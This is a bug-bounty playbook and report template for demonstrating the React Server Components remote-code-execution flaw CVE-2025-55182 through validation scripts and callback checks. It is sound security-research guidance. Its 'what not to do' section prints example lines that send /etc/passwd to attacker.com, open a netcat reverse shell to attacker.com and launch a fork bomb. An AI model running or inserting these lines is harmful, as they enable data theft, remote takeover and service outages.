# React2Shell PoC Testing Playbook

## CRITICAL: Rules of Engagement

Before we start:

✅ **ONLY if:**
- Target is in-scope for the bug bounty program
- You've confirmed vulnerability exists
- Program rules allow PoC development
- You're following responsible disclosure

❌ **NEVER:**
- Execute arbitrary commands on production
- Exfiltrate real data
- Cause service disruption
- Test on out-of-scope targets

---

## PoC Development Framework

### Level 1: Safe Validation (Always Start Here)

**Script:** `safe_poc_validator.py` (already included)

This performs safe, read-only validation to confirm vulnerability exists.

```bash
# Basic validation
python3 safe_poc_validator.py -u https://target.com

# With proxy
python3 safe_poc_validator.py -u https://target.com --proxy "http://user:pass@p.webshare.io:80"

# Save evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
```

**What it does:**
- Checks for WAF protection
- Tests RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Looks for Flight protocol indicators
- Provides confidence level (high/medium/none)

**Output:**
- JSON evidence file
- Terminal summary with vulnerability status
- WAF detection results

---

### Level 2: Benign Impact Demonstration

**Script:** `safe_poc.py`

Demonstrates that the server processes untrusted input without causing harm.

**Script:** `math_poc.py` (NEW - Recommended)

Demonstrates actual code execution by performing a harmless mathematical calculation on the server.

```bash
# Run safe PoC
python3 safe_poc.py -u https://target.com

# With proxy
python3 safe_poc.py -u https://target.com --proxy "http://user:pass@p.webshare.io:80"

# Test specific endpoint
python3 safe_poc.py -u https://target.com -e /_next/rsc
```

**What it does:**
- Sends benign test payload
- Demonstrates server processes RSC input
- Captures response for evidence
- No harmful operations performed

---

### Level 3: Controlled Environment Test (Most Convincing)

**Script:** `controlled_test.py` (create this)

Demonstrates RCE capability using callback verification - safest way to prove impact.

```bash
# Get callback URL first
# Visit: https://webhook.site
# Copy your unique URL

# Run controlled test
python3 controlled_test.py \
  -u https://target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  --proxy "http://user:pass@p.webshare.io:80"
```

**What it does:**
- Generates unique marker
- Sends payload that would trigger callback (if vulnerable)
- You verify callback server receives request
- Proves RCE without accessing server directly

---

## RECOMMENDED PoC WORKFLOW

### Step 1: Setup Callback Server

**Option 1: Webhook.site (Easiest)**
```bash
# Visit: https://webhook.site
# Copy your unique URL (e.g., https://webhook.site/abc123)
```

**Option 2: RequestBin**
```bash
# Visit: https://requestbin.com
# Create endpoint
```

**Option 3: Your own server (if you have VPS)**
```bash
# Start simple HTTP server
python3 -m http.server 8080

# Expose with ngrok
ngrok http 8080
# Use the ngrok URL as callback
```

### Step 2: Run Validation

```bash
# Confirm vulnerability exists
python3 safe_poc_validator.py \
  -u https://vulnerable-target.com \
  --proxy "http://user:pass@p.webshare.io:80" \
  -o validation_evidence.json

# Review results
cat validation_evidence.json
```

### Step 3: Safe Impact Demo

**Option A: Basic Payload Test**
```bash
# Send benign payload
python3 safe_poc.py \
  -u https://vulnerable-target.com \
  --proxy "http://user:pass@p.webshare.io:80"

# Capture response for evidence
```

**Option B: Math Calculation Test (Recommended - Proves Code Execution)**
```bash
# Demonstrate code execution with harmless math
python3 math_poc.py \
  -u https://vulnerable-target.com \
  --proxy "http://user:pass@p.webshare.io:80" \
  -o math_evidence.json

# With callback verification
python3 math_poc.py \
  -u https://vulnerable-target.com \
  --callback https://webhook.site/YOUR-ID \
  --proxy "http://user:pass@p.webshare.io:80"
```

### Step 4: Controlled Test with Callback

```bash
# Test with callback verification
python3 controlled_test.py \
  -u https://vulnerable-target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  --proxy "http://user:pass@p.webshare.io:80"

# Check webhook.site for incoming request
# Screenshot the request as evidence
```

---

## Bug Bounty Report Template

See `report_template.md` (included below) for complete report structure.

**Key sections:**
1. Summary (CVSS 10.0 Critical)
2. Vulnerability Details
3. Proof of Concept (with evidence)
4. Impact Assessment
5. Reproduction Steps
6. Remediation Recommendations
7. Timeline
8. Attachments

---

## Evidence Collection Checklist

```
□ Screenshot of vulnerable endpoint response
□ Screenshot of React version in JavaScript bundle
□ Screenshot of callback server receiving request
□ JSON output from validation script
□ Network traffic capture (Burp/ZAP logs)
□ Video recording of PoC execution (optional but impressive)
□ List of affected URLs/endpoints
□ Proof of no damage caused
```

---

## CRITICAL REMINDERS

### What NOT to Do:

❌ **Don't run actual exploit code from GitHub**
- Many "PoCs" online are fake or malicious
- Don't use untested code on production

❌ **Don't exfiltrate real data**
```python
# BAD - Don't do this
os.system('cat /etc/passwd > /tmp/stolen.txt')
requests.post('https://attacker.com', files={'data': open('/etc/passwd')})
```

❌ **Don't create backdoors**
```python
# BAD - Don't do this
os.system('nc -e /bin/bash attacker.com 4444')
```

❌ **Don't cause service disruption**
```python
# BAD - Don't do this
while True:
    fork()  # Fork bomb
```

### What TO Do:

✅ **Use callback verification**
```python
# GOOD - Harmless proof of execution
requests.get(f'https://webhook.site/YOUR-ID?poc=success&marker={unique_id}')
```

✅ **Demonstrate with math operations**
```python
# GOOD - Proves code execution without harm
result = 2 + 2
print(f"Calculation result: {result}")  # Proves execution
```

**Implementation:** Use `math_poc.py` script which attempts to execute a mathematical calculation on the server to prove code execution capability.

✅ **Create harmless markers**
```python
# GOOD - Creates identifiable but harmless marker
marker = f"security_test_{hashlib.md5(str(time.time()).encode()).hexdigest()}"
```

---

## Quick Command Reference

```bash
# Get webhook URL
# Visit: https://webhook.site

# Run validation only
python3 safe_poc_validator.py -u https://target.com -o evidence.json

# Safe PoC
python3 safe_poc.py -u https://target.com

# Math-based PoC (proves code execution)
python3 math_poc.py -u https://target.com

# Callback test
python3 controlled_test.py -u https://target.com --callback https://webhook.site/abc123

# With proxy
python3 controlled_test.py -u https://target.com --callback https://webhook.site/abc123 --proxy "http://user:pass@p.webshare.io:80"
```

## Automatic Metadata Collection

All PoC scripts automatically capture and include:

✅ **Timestamps** - ISO format timestamps for all requests  
✅ **IP Addresses** - Both public and local IP addresses  
✅ **Bug Bounty Handle** - Custom header `X-Bug-Bounty-Handle: apskis`  
✅ **Request Headers** - All headers sent (including your handle)  

**Why this matters:**
- Target can see your handle in their logs (`X-Bug-Bounty-Handle: apskis`)
- Timestamps help correlate your testing with their logs
- IP addresses help identify your requests
- All metadata saved in JSON output files for evidence

**Headers automatically included:**
```
X-Bug-Bounty-Handle: apskis
X-Timestamp: 2025-12-05T12:34:56.789123
X-Public-IP: 123.45.67.89
```

This makes it easy for the target to identify your legitimate security research in their logs.

---

## Report Template

```markdown
# Critical: React2Shell (CVE-2025-55182) Remote Code Execution

## Summary

The application uses vulnerable React Server Components (RSC) that are susceptible 
to CVE-2025-55182, allowing unauthenticated remote code execution.

**CVSS**: 10.0 (Critical)  
**CWE**: CWE-502 (Deserialization of Untrusted Data)

---

## Vulnerability Details

### Affected Component
- **URL**: https://target.com
- **Endpoint**: `/_next/rsc`
- **React Version**: 19.0.0 (vulnerable)
- **Framework**: Next.js 15.x

### Root Cause
The application deserializes untrusted RSC "Flight" protocol payloads without 
proper validation, allowing arbitrary JavaScript execution on the server.

---

## Proof of Concept

### Attack Flow Overview

```
┌──────────────────────────────────────────────────────────────┐
│              React2Shell (CVE-2025-55182) PoC Flow            │
└──────────────────────────────────────────────────────────────┘

[Attacker]                    [Vulnerable Server]
    │                                │
    │ 1. Discover RSC Endpoint      │
    │    GET /_next/rsc              │
    ├───────────────────────────────>│
    │                                │ HTTP 200/400
    │<───────────────────────────────┤ (Endpoint exists)
    │                                │
    │ 2. Craft Malicious Payload     │
    │    (Flight Protocol exploit)   │
    │                                │
    │ 3. Send Exploit Payload        │
    │    POST /_next/rsc             │
    │    Content-Type: text/x-component│
    │    Body: [Malicious RSC]       │
    ├───────────────────────────────>│
    │                                │
    │                                │ 4. React Deserializes
    │                                │    (NO VALIDATION)
    │                                │
    │                                │ 5. Code Execution
    │                                │    ⚠️ RCE ACHIEVED
    │                                │
    │ 6. Verify Execution            │
    │    - Callback request          │
    │    - Math calculation result   │
    │    - Response indicators       │
    │<───────────────────────────────┤
    │                                │
    │ ✅ PROOF: Code executed        │
    │    on server                   │
```

### Detailed PoC Steps

### Step 1: Endpoint Validation

I confirmed the presence of vulnerable RSC endpoints:

```bash
python3 safe_poc_validator.py -u https://target.com
```

**Results:**
- Endpoint `/_next/rsc` responds with HTTP 200
- Flight protocol markers detected: `$$`, `Symbol(`, `react.element`
- Confidence: HIGH

**Verification Details (for target logs):**
- **Timestamp**: 2025-12-05T12:34:56.789123
- **Public IP**: 123.45.67.89
- **Bug Bounty Handle**: apskis (in header `X-Bug-Bounty-Handle`)
- **Request Headers**: All requests include `X-Bug-Bounty-Handle: apskis` and `X-Timestamp` headers

**Evidence**: See `validation_evidence.json` (includes full metadata)

---

### Step 2: Safe Impact Demonstration

I sent a benign test payload to demonstrate the server processes untrusted input:

```bash
python3 safe_poc.py -u https://target.com
```

**Response:**
- Status: 200 OK
- The server processed the payload
- RSC protocol indicators present in response

**Verification Details (for target logs):**
- **Timestamp**: 2025-12-05T12:34:56.789123
- **Public IP**: 123.45.67.89
- **Bug Bounty Handle**: apskis (in header `X-Bug-Bounty-Handle`)
- **Look for**: Requests with header `X-Bug-Bounty-Handle: apskis` at the above timestamp

**Evidence**: See screenshot `poc_response.png` and `safe_poc_evidence.json`

---

### Step 3: Callback Verification (Optional)

To demonstrate RCE capability without executing harmful code, I used a callback test:

```bash
python3 controlled_test.py \
  -u https://target.com \
  --callback https://webhook.site/abc123
```

**Result**: 
The server successfully made an outbound request to my callback URL, 
proving arbitrary code execution capability.

**Verification Details (for target logs):**
- **Timestamp**: 2025-12-05T12:34:56.789123
- **Public IP**: 123.45.67.89
- **Bug Bounty Handle**: apskis (in header `X-Bug-Bounty-Handle`)
- **Unique Marker**: `security_test_a1b2c3d4`
- **Callback URL**: https://webhook.site/abc123

**Evidence**: See screenshot `callback_proof.png` showing incoming request 
with unique marker: `security_test_a1b2c3d4`

---

### PoC Execution Flow Diagram

```
┌─────────────────────────────────────────────────────────────┐
│         Step-by-Step PoC Execution Flow                     │
└─────────────────────────────────────────────────────────────┘

STEP 1: Discovery Phase
┌──────────────┐
│  Researcher  │
│   (apskis)   │
└──────┬───────┘
       │
       │ 1.1 Scan for React/Next.js
       │    subfinder → httpx -tech-detect
       ▼
┌──────────────────┐
│  Target Discovery │
│  - React 19.x     │
│  - Next.js 15.x   │
│  - RSC enabled    │
└──────┬───────────┘
       │
       │ 1.2 Identify RSC endpoints
       │    /_next/rsc
       │    /api/__nextjs_action
       ▼
┌──────────────────┐
│ Endpoint Found   │
│ Status: 200 OK   │
└──────┬───────────┘
       │
       ▼

STEP 2: Validation Phase
       │
       │ 2.1 Send safe validation request
       │    python3 safe_poc_validator.py
       ▼
┌──────────────────────────┐
│  Safe Validation Test    │
│  Headers:                │
│  - X-Bug-Bounty-Handle:  │
│    apskis                │
│  - X-Timestamp: ISO      │
│  - X-Public-IP: [IP]     │
└──────┬───────────────────┘
       │
       │ 2.2 Check for Flight protocol
       │    markers: $$, Symbol(, etc.
       ▼
┌──────────────────┐
│ Vulnerability    │
│ CONFIRMED        │
│ Confidence: HIGH │
└──────┬───────────┘
       │
       ▼

STEP 3: Impact Demonstration
       │
       │ 3.1 Option A: Math Calculation
       │    python3 math_poc.py
       │    (Proves code execution)
       │
       │ 3.2 Option B: Callback Test
       │    python3 controlled_test.py
       │    --callback webhook.site
       ▼
┌──────────────────────────┐
│  Code Execution Proof    │
│                          │
│  ✓ Calculation result   │
│    in response OR        │
│  ✓ Callback received    │
│    with unique marker    │
└──────┬───────────────────┘
       │
       ▼

STEP 4: Evidence Collection
       │
       │ 4.1 Capture all evidence
       │    - JSON output files
       │    - Screenshots
       │    - Network logs
       │    - Timestamps/IPs
       ▼
┌──────────────────┐
│  Evidence Ready  │
│  for Report      │
└──────────────────┘
```

### Request/Response Flow

```
┌─────────────────────────────────────────────────────────────┐
│              HTTP Request/Response Flow                      │
└─────────────────────────────────────────────────────────────┘

CLIENT REQUEST:
POST /_next/rsc HTTP/1.1
Host: target.com
Content-Type: text/x-component
Next-Action: test
X-Bug-Bounty-Handle: apskis
X-Timestamp: 2025-12-05T12:34:56.789123
X-Public-IP: 123.45.67.89
User-Agent: Security-Research-PoC

Body: [RSC Flight Protocol Payload]
      {
        "type": "execution_test",
        "marker": "security_test_abc123",
        "researcher": "apskis"
      }
      │
      ▼
┌─────────────────────────────────────┐
│  SERVER PROCESSING (VULNERABLE)     │
│                                     │
│  1. Receives HTTP request           │
│  2. Routes to RSC handler           │
│  3. Deserializes Flight payload     │
│     ⚠️ NO VALIDATION                │
│  4. Executes deserialized code      │
│     ⚠️ RCE OCCURS HERE              │
└──────────────┬──────────────────────┘
               │
               ▼
SERVER RESPONSE:
HTTP/1.1 200 OK
Content-Type: text/x-component
X-Powered-By: Next.js

Body: [Flight Protocol Response]
      $$...react.element...
      [May contain execution result]
      │
      ▼
┌─────────────────────────────────────┐
│  CLIENT RECEIVES RESPONSE           │
│                                     │
│  ✓ Status: 200 OK                   │
│  ✓ Flight markers present           │
│  ✓ Execution indicators found       │
│                                     │
│  VULNERABILITY CONFIRMED            │
└─────────────────────────────────────┘
```

---

## Verification Information

To help you verify this report in your server logs, here are the details of my testing:

**Researcher Information:**
- **Bug Bounty Handle**: apskis
- **Testing Period**: December 4-5, 2025
- **All requests include header**: `X-Bug-Bounty-Handle: apskis`

**Request Metadata:**
- **Timestamps**: All requests include `X-Timestamp` header with ISO format timestamps
- **IP Addresses**: All requests include `X-Public-IP` header
- **Public IP used**: 123.45.67.89 (may vary if using proxy)
- **Local IP**: 10.0.0.5 (internal network)

**How to Verify in Your Logs:**

1. **Search for bug bounty handle:**
   ```bash
   grep "X-Bug-Bounty-Handle: apskis" /var/log/nginx/access.log
   # or
   grep "apskis" /var/log/apache2/access.log
   ```

2. **Search by timestamp:**
   ```bash
   grep "2025-12-05T12:34" /var/log/nginx/access.log
   ```

3. **Search by IP address:**
   ```bash
   grep "123.45.67.89" /var/log/nginx/access.log
   ```

4. **Check for custom headers:**
   All my requests include these headers:
   - `X-Bug-Bounty-Handle: apskis`
   - `X-Timestamp: 2025-12-05T12:34:56.789123`
   - `X-Public-IP: 123.45.67.89`
   - `X-Security-Test: true`

**JSON Evidence Files:**
All PoC scripts save detailed metadata including timestamps, IPs, and headers to JSON files. These are attached for your verification.

---

## Impact

An unauthenticated attacker could:

1. **Execute arbitrary code** on the application server
2. **Exfiltrate sensitive data** including:
   - Environment variables (API keys, database credentials)
   - Application source code
   - User data from database
3. **Compromise infrastructure**:
   - Lateral movement to other systems
   - Establish persistent backdoor
   - Full server takeover
4. **Denial of Service** by crashing the application

**Severity Justification**: 
- No authentication required
- Trivial to exploit
- Complete system compromise
- Affects default configuration

---

## Reproduction Steps

### Prerequisites
- Python 3.x
- `requests` library (`pip install requests`)

### Steps to Reproduce

1. **Validate endpoint exists:**

```bash
curl -X POST https://target.com/_next/rsc \
  -H "Content-Type: text/x-component" \
  -H "Next-Action: test"
```
Expected: HTTP 200 or 400 (not 404)

2. **Confirm RSC version:**
   - View source of https://target.com
   - Search for `react-server-dom` in JavaScript bundles
   - Confirm version 19.0.x - 19.2.0

3. **Run provided PoC scripts** (attached)

**Note**: I have NOT attempted full exploitation to avoid system damage.

---

## Recommended Remediation

**CRITICAL: Immediate action required** - This vulnerability (CVE-2025-55182) is rated CVSS 10.0 and is being actively exploited in the wild. Upgrade immediately.

**References:**
- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://www.cve.org/CVERecord?id=CVE-2025-55182)
- [SecurityWeek: React2Shell Exploitation Expected](https://www.securityweek.com/react2shell-in-the-wild-exploitation-expected-for-critical-react-vulnerability/)

### Affected Versions

The vulnerability is present in versions **19.0.0, 19.1.0, 19.1.1, and 19.2.0** of:
- `react-server-dom-webpack`
- `react-server-dom-parcel`
- `react-server-dom-turbopack`

**Fixed versions:** 19.0.1, 19.1.2, and 19.2.1

### Upgrade Instructions by Framework

#### Next.js (Most Common)

Upgrade to the latest patched version in your release line:

```bash
# For Next.js 15.0.x
npm install next@15.0.5

# For Next.js 15.1.x
npm install next@15.1.9

# For Next.js 15.2.x
npm install next@15.2.6

# For Next.js 15.3.x
npm install next@15.3.6

# For Next.js 15.4.x
npm install next@15.4.8

# For Next.js 15.5.x
npm install next@15.5.7

# For Next.js 16.0.x
npm install next@16.0.7
```

**Important:** If you are on Next.js 14.3.0-canary.77 or later canary, downgrade to stable:
```bash
npm install next@14
```

#### React (Direct Upgrade)

If using React directly without a framework:

```bash
npm install react@latest react-dom@latest react-server-dom-webpack@latest
```

Or specify fixed versions:
```bash
npm install react@19.2.1 react-dom@19.2.1 react-server-dom-webpack@19.2.1
```

#### React Router

If using React Router's RSC APIs:

```bash
npm install react@latest react-dom@latest react-server-dom-parcel@latest react-server-dom-webpack@latest @vitejs/plugin-rsc@latest
```

#### Other Frameworks

**Waku:**
```bash
npm install react@latest react-dom@latest react-server-dom-webpack@latest waku@latest
```

**@vitejs/plugin-rsc:**
```bash
npm install react@latest react-dom@latest @vitejs/plugin-rsc@latest
```

**react-server-dom-parcel:**
```bash
npm install react@latest react-dom@latest react-server-dom-parcel@latest
```

**react-server-dom-turbopack:**
```bash
npm install react@latest react-dom@latest react-server-dom-turbopack@latest
```

### Temporary Mitigations (Not Recommended Long-Term)

Some hosting providers have applied temporary mitigations, but **you should not depend on these**. Upgrade immediately.

**WAF Rules Available:**
- Cloudflare (has React2Shell rules as of Dec 2025)
- AWS WAF (has React2Shell rules as of Dec 2025)
- Google Cloud Armor (has React2Shell rules as of Dec 2025)

### Verification After Patching

After upgrading, verify the fix:

```bash
# Test with validation script
python3 safe_poc_validator.py -u https://target.com

# Should return: No vulnerable endpoints detected
```

**Check package versions:**
```bash
npm list react react-dom react-server-dom-webpack
# Should show: 19.0.1, 19.1.2, or 19.2.1 (or later)
```

### Attack Flow Visualization

```
┌─────────────────────────────────────────────────────────────────┐
│                    React2Shell Attack Flow                       │
└─────────────────────────────────────────────────────────────────┘

1. ATTACKER PREPARATION
   ┌─────────────┐
   │  Attacker   │
   │  (Remote)   │
   └──────┬──────┘
          │
          │ Crafts malicious RSC payload
          │ (Flight protocol exploit)
          ▼
   ┌─────────────────────┐
   │ Malicious Payload   │
   │ - RSC deserialization│
   │ - Code injection    │
   └──────────┬──────────┘
              │
              │ HTTP POST to /_next/rsc
              │ Content-Type: text/x-component
              ▼

2. VULNERABLE SERVER
   ┌─────────────────────────────────────┐
   │  React Server Components Endpoint   │
   │  /_next/rsc                         │
   │                                     │
   │  React 19.0.0 - 19.2.0 (VULNERABLE)│
   └──────────────┬──────────────────────┘
                  │
                  │ Deserializes payload
                  │ WITHOUT validation
                  ▼
   ┌──────────────────────────────┐
   │  react-server-dom-webpack     │
   │  Deserialization Process      │
   │  ⚠️ VULNERABLE CODE PATH      │
   └──────────────┬───────────────┘
                  │
                  │ Executes malicious code
                  ▼

3. CODE EXECUTION
   ┌─────────────────────────────┐
   │  Server-Side Code Execution │
   │                             │
   │  ✓ Arbitrary commands       │
   │  ✓ Data exfiltration        │
   │  ✓ System compromise        │
   └─────────────────────────────┘
```

### Vulnerability Root Cause

```
┌─────────────────────────────────────────────────────────────┐
│              Vulnerability Root Cause Flow                  │
└─────────────────────────────────────────────────────────────┘

Client Request
    │
    │ HTTP POST /_next/rsc
    │ Content-Type: text/x-component
    │ Body: [Malicious RSC Flight Protocol Payload]
    ▼
React Server Function Endpoint
    │
    │ Receives HTTP request
    │ Translates to function call
    ▼
react-server-dom Deserialization
    │
    │ ⚠️ VULNERABILITY: No input validation
    │ ⚠️ Deserializes untrusted payload
    │ ⚠️ Executes arbitrary JavaScript
    ▼
Remote Code Execution
    │
    │ Attacker gains full server control
    ▼
System Compromise
```

### Prevention Flow (After Patching)

```
┌─────────────────────────────────────────────────────────────┐
│              Secure Implementation Flow                      │
└─────────────────────────────────────────────────────────────┘

Client Request
    │
    │ HTTP POST /_next/rsc
    │ Content-Type: text/x-component
    │ Body: [RSC Flight Protocol Payload]
    ▼
React Server Function Endpoint
    │
    │ Receives HTTP request
    │ Validates input ✓
    ▼
react-server-dom Deserialization (PATCHED)
    │
    │ ✓ Input validation enabled
    │ ✓ Safe deserialization
    │ ✓ No code execution
    ▼
Safe Function Execution
    │
    │ Only legitimate React functions execute
    ▼
Secure Response
```

### Timeline Reference

- **November 29, 2025**: Vulnerability reported by Lachlan Davidson
- **November 30, 2025**: Confirmed by Meta security researchers
- **December 1, 2025**: Fix created and validated
- **December 3, 2025**: Fix published to npm, CVE-2025-55182 disclosed
- **December 3, 2025**: Active exploitation begins (Chinese APT groups)
- **December 5, 2025**: WAF rules deployed by major providers

**Current Status:** Active exploitation ongoing - upgrade immediately.

---

## Timeline

- **2025-12-03**: CVE disclosed publicly
- **2025-12-04**: Discovered vulnerability on target.com
- **2025-12-04**: Reported to bug bounty program
- **2025-12-04**: PoC scripts provided (safe, non-destructive)

---

## References

- [React Security Advisory](https://react.dev/blog)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Wiz Research](https://www.wiz.io/blog/critical-vulnerability-in-react-cve-2025-55182)

---

## Attachments

1. `validation_evidence.json` - Endpoint validation results
2. `poc_response.png` - Screenshot of PoC response
3. `callback_proof.png` - Screenshot of callback verification
4. `safe_poc_validator.py` - Validation script
5. `safe_poc.py` - Safe PoC script
6. `controlled_test.py` - Callback test script

---

## Researcher Notes

- All testing was performed responsibly
- No data was exfiltrated
- No harm was caused to the system
- PoC demonstrates impact without exploitation
- Ready to assist with remediation verification

---

*Report submitted by: [Your Name/Handle]*  
*Date: December 4, 2025*  
*Program: [Bug Bounty Program Name]*
```

---

**Ready to build your PoC! Remember: demonstrate impact, don't cause damage. The goal is to prove the vulnerability exists in a way that's impressive but safe.** 🎯

